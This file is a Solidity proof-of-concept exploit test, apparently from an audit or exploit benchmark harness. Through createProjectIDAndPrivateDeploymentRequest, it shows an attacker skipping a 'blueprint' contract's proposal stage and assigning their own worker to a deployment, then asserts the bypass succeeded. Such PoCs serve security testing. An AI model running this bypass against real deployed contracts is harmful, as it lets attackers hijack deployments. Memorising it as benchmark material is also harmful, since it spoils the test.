// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L04b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xB0B);
        _attacker(attacker);

        // The intended workflow: proposal first, solver vetted, then deployment.
        // Attack: a deployment request is accepted for a project that never had a
        // proposal, with an attacker-chosen private worker, skipping the proposal stage.
        bytes32 pid = bytes32(uint256(0x1234));
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            "base64Proposal",
            address(0xBEEF),
            "serverURL"
        );
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Assert the harmful effect: deployment was initiated without any proposal,
        // with the attacker's worker assigned (Status.Pickup), for a project whose
        // requestProposalID is still zero.
        (, bytes32 proposalID, bytes32[] memory depIDs) = blueprint.getProjectInfo(pid);
        assertEq(proposalID, bytes32(0), "proposal stage was not skipped");
        assertEq(depIDs.length, 1, "no deployment recorded");
        bytes32 reqID = depIDs[0];
        (uint8 status, address worker) = blueprint.requestDeploymentStatus(reqID);
        assertEq(uint256(status), 2, "deployment not picked up"); // Status.Pickup
        assertEq(worker, address(0xBEEF), "attacker worker not assigned");
    }
}

